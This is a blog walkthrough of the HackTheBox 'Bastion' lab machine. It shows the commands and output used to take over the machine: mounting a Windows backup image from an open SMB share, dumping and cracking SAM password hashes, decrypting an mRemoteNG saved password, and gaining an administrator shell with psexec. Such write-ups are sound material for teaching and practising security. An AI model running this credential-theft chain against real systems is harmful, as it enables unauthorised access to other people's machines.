---
title: "Hackthebox Bastion Walkthrough"
description: "Hackthebox Bastion Walkthrough"
date: 2026-12-16 00:00:00 +0530
categories: [Walkthrough]
tags: [hackthebox,Bastion,Walkthrough,Windows]
image :
    path : /assets/img/bastion/banner.png
---

- Bastion is a Windows Easy Level Machine . i find an open smb Backups share holding a windows image backup , mount the vhd to pull the SAM and SYSTEM hives , crack L4mpje's hash for ssh , and then decrypt an mRemoteNG saved connection to recover the administrator password .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- i started with a simple nmap scan . ssh is OpenSSH for windows and smb is open , so i listed the shares anonymously .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/bastion]
└─$ smbclient -N -L //10.129.136.29/
	Sharename       Type      Comment
	---------       ----      -------
	ADMIN$          Disk      Remote Admin
	Backups         Disk      
	C$              Disk      Default share
	IPC$            IPC       Remote IPC
```

- the Backups share is readable . inside is a note and a WindowsImageBackup folder containing two large vhd files from L4mpje's PC .

```
smb: \> ls
  note.txt                           AR      116
  WindowsImageBackup                 Dn        0
```

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
-----

- pulling the whole vhd over smb kept timing out , so i mounted the share with cifs and then mounted the larger vhd read only with guestmount .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/bastion]
└─$ sudo mount -t cifs //10.129.136.29/Backups /mnt/backups

┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs/bastion]
└─$ sudo guestmount --add "/mnt/backups/WindowsImageBackup/L4mpje-PC/Backup 2019-02-22 124351/9b9cfbc4-369e-11e9-a17c-806e6f6e6963.vhd" --inspector --ro /mnt/second
```

- that gives me the full windows filesystem of the backup , so i copied out the SAM and SYSTEM registry hives and dumped the local hashes with secretsdump .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs]
└─$ sudo impacket-secretsdump -sam SAM -system SYSTEM local
Administrator:500:aad3b435b51404eeaad3b435b51404ee:31d6cfe0d16ae931b73c59d7e0c089c0:::
L4mpje:1000:aad3b435b51404eeaad3b435b51404ee:26112010952d963c8dc4217daec986d9:::
```

- the administrator hash is the empty password , but L4mpje's hash cracked instantly with hashcat .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs]
└─$ hashcat -m 1000 -a 0 hash.txt /usr/share/wordlists/rockyou.txt
26112010952d963c8dc4217daec986d9:bureaulampje
```

- i ssh'd in as L4mpje and read the user flag .

```
┌──(kali㉿kali)-[~/Desktop/Hackthebox/Labs]
└─$ ssh L4mpje@10.129.136.29
l4mpje@BASTION C:\Users\L4mpje\Desktop>type user.txt
```

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- looking through program files i spotted mRemoteNG installed , a remote connection manager that stores saved credentials in confCons.xml . i grabbed that file from L4mpje's roaming profile .

```
l4mpje@BASTION C:\Users\L4mpje\AppData\Roaming\mRemoteNG>type confCons.xml
    <Node Name="DC" ... Username="Administrator" Password="aEWNFV5uGcjUHF0uS17QTdT9kVqtKCPeoC0Nw5dmaPFjNQ2kt/zO5xDqE4HdVmHAowVRdC7emf7lWWA10dQKiw==" ... />
```

- mRemoteNG uses a known encryption scheme that can be reversed , so i decrypted the stored password offline and recovered the administrator credentials .

```
┌──(kali㉿kali)-[~/…/bastion/mRemoteNG_password_decrypt]
└─$ ./mremoteng_decrypt.py confCons.xml
Name: DC
Username: Administrator
Password: thXLHM96BeKL0ER2
```

- with those creds i used psexec to land an administrator shell and read root .

```
┌──(kali㉿kali)-[~/…/bastion/mRemoteNG_password_decrypt]
└─$ impacket-psexec Administrator:thXLHM96BeKL0ER2@10.129.136.29
C:\Users\Administrator\Desktop> type root.txt
```

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------

I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
